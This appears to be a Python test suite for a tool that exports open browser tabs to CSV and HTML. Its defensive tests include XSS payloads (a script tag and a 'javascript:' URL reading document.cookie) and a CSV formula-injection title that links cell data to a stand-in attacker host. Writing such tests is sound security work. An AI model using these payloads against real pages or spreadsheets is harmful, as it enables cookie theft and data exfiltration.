"""Tests for the open-tabs CSV export.

Run:  ./.venv/bin/python tests/test_tabexport.py
"""

from __future__ import annotations

import csv
import os
import sys
import tempfile

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

import tabexport  # noqa: E402


def test_csv_roundtrip_has_all_columns():
    rows = [
        tabexport.Tab(browser="Safari", window=1, tab=2, active="yes",
                      title="Hello, world", url="https://example.com/a,b"),
        tabexport.Tab(browser="Firefox", window=1, tab=1, active="no",
                      pinned="yes", last_accessed="2026-07-15T12:00:00",
                      title="Wiki", url="https://wikipedia.org"),
    ]
    with tempfile.TemporaryDirectory() as d:
        path = os.path.join(d, "out.csv")
        n = tabexport.write_csv(rows, path)
        assert n == 2
        with open(path, newline="", encoding="utf-8") as f:
            got = list(csv.reader(f))
    assert got[0] == tabexport.FIELDS
    # Commas in title/URL must survive (proper CSV quoting).
    assert got[1][tabexport.FIELDS.index("title")] == "Hello, world"
    assert got[1][tabexport.FIELDS.index("url")] == "https://example.com/a,b"
    assert got[2][tabexport.FIELDS.index("pinned")] == "yes"


def test_firefox_gather_pulls_extras(monkeypatch=None):
    """Firefox rows carry title/url + active/pinned/last_accessed."""
    import types
    fake_profile = types.SimpleNamespace(name="p")
    session = {
        "windows": [{
            "selected": 2,
            "tabs": [
                {"pinned": True, "lastAccessed": 1_700_000_000_000,
                 "entries": [{"title": "Pinned home", "url": "https://home"}]},
                {"entries": [{"title": "Second", "url": "https://second"}]},
                {"entries": []},  # not restored yet: a row, without a page
                {"index": 1,      # went Back: showing the first of two
                 "entries": [{"title": "A", "url": "https://a"},
                             {"title": "B", "url": "https://b"}]},
            ],
        }],
    }
    orig_profiles = tabexport.tabcount.active_profiles
    orig_read = tabexport.tabcount._read_firefox_session
    browser = types.SimpleNamespace(name="Firefox", app_support="Firefox")
    try:
        tabexport.tabcount.active_profiles = lambda app: [fake_profile, fake_profile]
        tabexport.tabcount._read_firefox_session = lambda p: session
        rows = tabexport._firefox_gather(browser)
        # An unreadable profile must be reported, not left out.
        tabexport.tabcount._read_firefox_session = lambda p: None
        try:
            tabexport._firefox_gather(browser)
            raise AssertionError("unreadable profile was skipped silently")
        except tabexport.ExportError:
            pass
    finally:
        tabexport.tabcount.active_profiles = orig_profiles
        tabexport.tabcount._read_firefox_session = orig_read

    # Two profiles: windows keep distinct numbers, and the export agrees with
    # the count shown in the menu bar.
    assert {r.window for r in rows} == {1, 2}
    assert len(rows) == 2 * tabexport.tabcount._count_session_tabs(session)
    rows = rows[:4]
    assert (rows[2].title, rows[2].url) == ("", "")
    assert rows[3].url == "https://a"
    assert rows[0].pinned == "yes"
    assert rows[0].last_accessed.startswith("20")  # ISO timestamp
    assert rows[1].active == "yes"                 # tab 2 == selected
    assert rows[0].title == "Pinned home"


def test_html_export_escapes_and_links_safely():
    """The HTML report must never let tab data become markup or a live
    javascript: link, and must linkify normal http(s) URLs."""
    rows = [
        tabexport.Tab(browser="Evil", window=1, tab=1, active="no",
                      title='<script>alert(1)</script>',
                      url="javascript:alert(document.cookie)"),
        tabexport.Tab(browser="Edge", window=1, tab=2, active="yes",
                      title="Normal & fine",
                      url="https://example.com/a?x=1&y=2"),
    ]
    with tempfile.TemporaryDirectory() as d:
        path = os.path.join(d, "out.html")
        assert tabexport.write_html(rows, path) == 2
        doc = open(path, encoding="utf-8").read()

    # No injected markup, and the javascript: URL is never an href.
    assert "<script>alert(1)</script>" not in doc
    assert 'href="javascript:' not in doc
    # The safe URL is a real link with its ampersand escaped.
    assert 'href="https://example.com/a?x=1&amp;y=2"' in doc
    assert 'rel="noopener noreferrer"' in doc
    # Exactly one script block: our own sorting code.
    assert doc.count("<script>") == 1


def test_html_has_same_columns_as_csv():
    assert set(tabexport._HTML_FIELDS) == set(tabexport.FIELDS)


def test_csv_footer_disclaimer_does_not_corrupt_the_data():
    """The provenance line sits at the end and stays out of the way: real rows
    still parse, and the note is a single trailing row."""
    rows = [tabexport.Tab(browser="Edge", window=1, tab=1, active="yes",
                          title="Hi", url="https://example.com")]
    with tempfile.TemporaryDirectory() as d:
        path = os.path.join(d, "out.csv")
        assert tabexport.write_csv(rows, path) == 1        # counts tabs, not lines
        with open(path, newline="", encoding="utf-8") as f:
            parsed = list(csv.DictReader(f))

    data = [r for r in parsed if r.get("url")]
    assert len(data) == 1 and data[0]["browser"] == "Edge"  # data intact
    note = parsed[-1]["browser"]
    assert note.startswith("Generated by")
    for token in (tabexport.appinfo.APP_NAME, tabexport.appinfo.VERSION,
                  tabexport.appinfo.GITHUB_REPO):
        assert token in note                                # app info present


def _gather_with_reply(gather, reply):
    import types
    orig = tabexport.tabcount._osascript
    try:
        tabexport.tabcount._osascript = lambda script, timeout=5: reply
        return gather(types.SimpleNamespace(name="Edge"), "com.microsoft.edgemac")
    finally:
        tabexport.tabcount._osascript = orig


def test_a_failed_read_raises_instead_of_looking_empty():
    """Regression for issue #1: a timeout used to return [], which the UI then
    reported as "no open tabs" — silent data loss. It must raise instead."""
    for gather in (tabexport._chromium_gather, tabexport._safari_gather):
        for reply in ((False, "timeout"), (False, "error: changing (9001)"),
                      (True, "garbled")):
            try:
                _gather_with_reply(gather, reply)
                raise AssertionError(f"{gather.__name__} silently accepted {reply}")
            except tabexport.ExportError:
                pass
        # Quitting in the meantime is not a failure.
        assert _gather_with_reply(gather, (True, "not-running")) == []


def test_missing_values_become_empty():
    reply = "\x1f".join(["1", "2", "2", "normal", "false", "missing value", "missing value"])
    row, = _gather_with_reply(tabexport._chromium_gather, (True, reply))
    assert (row.title, row.url, row.active, row.loading) == ("", "", "yes", "no")


def test_csv_neutralises_formulas():
    """Titles come from web pages; a spreadsheet must not execute them (issue #14)."""
    titles = ['=HYPERLINK("https://evil.example/?"&A1,"x")', "+1", "-5 °C in Madrid",
              "@SUM(A1)", "\t=1", "Plain = title"]
    rows = [tabexport.Tab(browser="E", window=1, tab=i, title=x, url="https://a")
            for i, x in enumerate(titles, 1)]
    with tempfile.TemporaryDirectory() as d:
        path = os.path.join(d, "out.csv")
        tabexport.write_csv(rows, path)
        with open(path, newline="", encoding="utf-8") as f:
            got = [r["title"] for r in csv.DictReader(f) if r["url"]]
    assert got == ["'" + x for x in titles[:5]] + ["Plain = title"]


def test_exports_are_private_even_when_overwriting():
    with tempfile.TemporaryDirectory() as d:
        for write in (tabexport.write_csv, tabexport.write_html):
            path = os.path.join(d, write.__name__)
            open(path, "w").close()
            os.chmod(path, 0o644)
            write([], path)
            assert os.stat(path).st_mode & 0o777 == 0o600


def test_html_policy_allows_exactly_our_script():
    import base64
    import hashlib
    with tempfile.TemporaryDirectory() as d:
        path = os.path.join(d, "out.html")
        tabexport.write_html([], path)
        doc = open(path, encoding="utf-8").read()
    script = doc.split("<script>")[1].split("</script>")[0]
    digest = base64.b64encode(hashlib.sha256(script.encode()).digest()).decode()
    assert f"script-src 'sha256-{digest}'" in doc
    assert "default-src 'none'" in doc


def test_applescript_booleans_become_yes_no():
    """The bulk query returns true/false; the CSV column uses yes/no."""
    assert tabexport._yesno("true") == "yes"
    assert tabexport._yesno("false") == "no"
    assert tabexport._yesno("") == ""


if __name__ == "__main__":
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            fn()
    print("all tab-export tests passed")
